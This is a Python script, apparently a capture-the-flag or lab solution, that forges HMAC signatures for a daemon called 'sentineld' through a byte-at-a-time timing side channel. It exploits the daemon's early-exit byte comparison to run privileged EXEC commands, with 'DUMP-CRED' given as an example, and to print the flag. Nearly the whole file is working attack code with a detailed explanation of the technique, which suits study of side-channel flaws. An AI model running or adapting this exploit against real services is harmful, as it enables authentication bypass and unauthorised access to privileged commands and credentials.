#!/usr/bin/env python3
"""Byte-at-a-time timing attack against sentineld's EXEC signature check.

sentineld (see docker/sentineld.c) accepts:

    EXEC <message> <sig_hex>

and grants the privileged command named by <message> only if <sig_hex>
(16 hex chars = 8 raw bytes) equals HMAC-SHA256(SENTINEL_KEY, message)[:8].
SENTINEL_KEY is generated randomly at daemon startup and never written
anywhere this attack can read it.

The bug: the comparison in verify_signature() is a plain early-exit
byte-by-byte loop -- NOT a constant-time compare (OpenSSL's
CRYPTO_memcmp(), Python's hmac.compare_digest(), etc.). It charges a
fixed per-byte cost to every byte it actually visits, and it stops
visiting bytes the instant it finds a mismatch. That means: the more
LEADING bytes of your guess are correct, the longer the response takes,
because the loop runs one iteration further before giving up.

This script exploits exactly that, one byte at a time:

  for each of the 8 signature bytes (left to right):
      for each of the 256 possible byte values:
          send EXEC <message> <already-confirmed-bytes><candidate><padding>
          time the round trip, repeated several times, keep the MINIMUM
          (the true per-byte cost is a lower bound; noise only ever adds
          delay, it never removes it, so min() is the right aggregator)
      the candidate with the LARGEST minimum round trip is almost
      certainly correct -- it made the comparison loop run one byte
      further than every wrong guess did.

No key is ever read, guessed outright, or brute-forced as a whole --
only inferred one byte at a time from timing, which is the point.

Usage:
    python3 timing_attack.py <host> <port> <message> [--samples N]

Prints progress to stderr and, on success, the forged signature and the
daemon's final EXEC reply (which contains the flag) to stdout.
"""
import argparse
import socket
import sys
import time

SIG_LEN = 8  # bytes; matches sentineld.c's SIG_LEN


class Conn:
    """One persistent TCP connection, reused for every probe -- avoids
    paying a fresh TCP handshake's jitter on every single timing sample."""

    def __init__(self, host, port):
        self.sock = socket.create_connection((host, port), timeout=5)
        self.sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        self.rf = self.sock.makefile("rb")
        self._drain_banner()

    def _drain_banner(self):
        while True:
            line = self.rf.readline()
            if not line or line.startswith(b"Commands:"):
                break

    def exec_probe(self, message, sig_hex):
        """Sends one EXEC command, returns (elapsed_seconds, reply_line)."""
        line = f"EXEC {message} {sig_hex}\n".encode()
        t0 = time.perf_counter_ns()
        self.sock.sendall(line)
        reply = self.rf.readline()
        t1 = time.perf_counter_ns()
        return (t1 - t0) / 1e9, reply.decode(errors="replace").rstrip("\n")

    def close(self):
        try:
            self.sock.close()
        except OSError:
            pass


def probe_many(conn, message, sig_hex, samples):
    """Returns the MINIMUM round-trip time across `samples` repeated
    probes of the same candidate signature. min() because real per-byte
    cost is a hard lower bound -- scheduling/network noise can only ever
    make a sample slower than that floor, never faster."""
    best = None
    for _ in range(samples):
        elapsed, _reply = conn.exec_probe(message, sig_hex)
        if best is None or elapsed < best:
            best = elapsed
    return best


def forge_signature(host, port, message, samples=7, verbose=True):
    conn = Conn(host, port)
    confirmed = bytearray()

    # Bytes 0..SIG_LEN-2: timing leaks them, because a correct guess makes
    # the comparison loop visit one MORE byte (the next one) than a wrong
    # guess does before giving up. That "one more byte visited" costs one
    # more delay -- that's the whole signal.
    #
    # The very last byte is a structural special case: whether it's right
    # or wrong, the loop visits it exactly once and then returns (there is
    # no byte SIG_LEN to go on and delay for) -- so a correct last byte and
    # an incorrect one cost IDENTICAL time. Timing genuinely carries no
    # information about the last byte. That's fine: once every earlier byte
    # is confirmed, only 256 full candidates remain, so the last byte is
    # simply confirmed directly from the daemon's functional response
    # (ERR vs OK) -- exactly what a real attacker would do once timing has
    # done all the narrowing it can.
    for pos in range(SIG_LEN - 1):
        scores = [0.0] * 256
        for candidate in range(256):
            trial = bytes(confirmed) + bytes([candidate]) + bytes(SIG_LEN - len(confirmed) - 1)
            sig_hex = trial.hex()
            scores[candidate] = probe_many(conn, message, sig_hex, samples)

        ranked = sorted(range(256), key=lambda c: scores[c], reverse=True)
        best, second = ranked[0], ranked[1]
        margin = scores[best] - scores[second]
        confirmed.append(best)

        if verbose:
            print(
                f"[*] byte {pos}: 0x{best:02x} "
                f"(t={scores[best]*1000:.2f}ms, runner-up 0x{second:02x} "
                f"t={scores[second]*1000:.2f}ms, margin={margin*1000:.2f}ms)",
                file=sys.stderr,
            )

    if verbose:
        print(f"[*] byte {SIG_LEN-1}: no timing signal possible on the final byte "
              f"(nothing left to visit afterward) -- confirming it directly from "
              f"the functional response instead (256 candidates, no timing needed).",
              file=sys.stderr)
    for candidate in range(256):
        trial = bytes(confirmed) + bytes([candidate])
        _elapsed, reply = conn.exec_probe(message, trial.hex())
        if not reply.startswith("ERR"):
            confirmed.append(candidate)
            if verbose:
                print(f"[*] byte {SIG_LEN-1}: 0x{candidate:02x} (functional match: {reply!r})",
                      file=sys.stderr)
            break
    else:
        raise RuntimeError("could not confirm final signature byte -- unexpected")

    conn.close()
    return bytes(confirmed)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("host")
    ap.add_argument("port", type=int)
    ap.add_argument("message", help="attacker-chosen message to forge a signature for, "
                                     "e.g. SENTINEL-SELFTEST or DUMP-CRED")
    ap.add_argument("--samples", type=int, default=7,
                     help="timing samples per candidate byte value (min-aggregated)")
    args = ap.parse_args()

    print(f"[*] Forging a Sentinel signature for message={args.message!r} "
          f"via timing side channel ({args.samples} samples/candidate)...", file=sys.stderr)
    t_start = time.time()
    sig = forge_signature(args.host, args.port, args.message, samples=args.samples)
    elapsed = time.time() - t_start
    print(f"[*] Forged signature: {sig.hex()} (in {elapsed:.1f}s, key never read)", file=sys.stderr)

    conn = Conn(args.host, args.port)
    _elapsed, reply_first = conn.exec_probe(args.message, sig.hex())
    # EXEC's full reply is multi-line; keep draining until the socket
    # would block a beat -- simplest robust way is a short recv loop.
    conn.sock.settimeout(1.0)
    out = reply_first + "\n"
    try:
        while True:
            chunk = conn.rf.readline()
            if not chunk:
                break
            out += chunk.decode(errors="replace")
    except socket.timeout:
        pass
    conn.close()
    print(out)


if __name__ == "__main__":
    main()
